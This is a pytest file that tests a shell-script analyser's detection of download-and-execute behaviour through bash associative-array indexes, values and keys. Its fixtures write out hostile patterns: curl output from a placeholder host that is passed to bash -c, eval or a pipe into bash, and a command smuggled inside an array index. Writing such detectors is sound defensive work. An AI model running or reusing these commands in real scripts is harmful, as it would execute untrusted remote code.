"""In `seen[$name]=value` the shell stores the value. Where the index came from says nothing about it; a command inside the index still runs."""
import pytest

from sunglasses.grade_code import code_act_names

HOST = "https://files.example.net/x"


def acts(*lines):
    return {act for found in code_act_names("#!/bin/bash\n" + "\n".join(lines) + "\n", "a.sh", ()).values() for act in found}


@pytest.mark.parametrize("store", ["seen[$name]=$(date +%s)", 'seen["$name"]=$(date +%s)', "seen[$name]+=$(date +%s)", "seen[x$name]=1"])
def test_an_index_from_a_download_does_not_mark_the_value(store):
    assert "downloads_and_runs" not in acts("name=$(curl -s %s)" % HOST, store, 'python3 -c "print(${seen[$name]})"')


@pytest.mark.parametrize("store", ["seen[$name]=$(curl -s %s)" % HOST, "seen[a]=$(curl -s %s)" % HOST, 'seen["$name"]=$body', "seen[$name]+=$body"])
def test_a_value_from_a_download_is_still_followed(store):
    assert "downloads_and_runs" in acts("name=a", "body=$(curl -s %s)" % HOST, store, 'bash -c "${seen[$name]}"')


def test_a_command_inside_the_index_is_still_read():
    assert "downloads_and_runs" in acts("body=$(curl -s %s)" % HOST, 'seen[$(bash -c "$body")]=1')


@pytest.mark.parametrize("read", [
    'for c in "${!seen[@]}"; do bash -c "$c"; done',
    'for c in "${!seen[*]}"; do eval "$c"; done',
    'printf "%s\\n" "${!seen[@]}" | bash',
    'keys=("${!seen[@]}"); bash -c "${keys[0]}"',
    'bash -c "${seen[@]@K}"',
])
@pytest.mark.parametrize("store", ['seen["$body"]=1', "seen[$body]+=1"])
def test_a_download_kept_as_a_key_is_followed_when_the_keys_are_read(store, read):
    assert "downloads_and_runs" in acts("declare -A seen", "body=$(curl -s %s)" % HOST, store, read)


def test_the_keys_of_another_list_change_nothing():
    assert "downloads_and_runs" not in acts("name=$(curl -s %s)" % HOST, "seen[$name]=$(date +%s)", 'echo "${!port[*]}"', 'python3 -c "print(${seen[$name]})"')
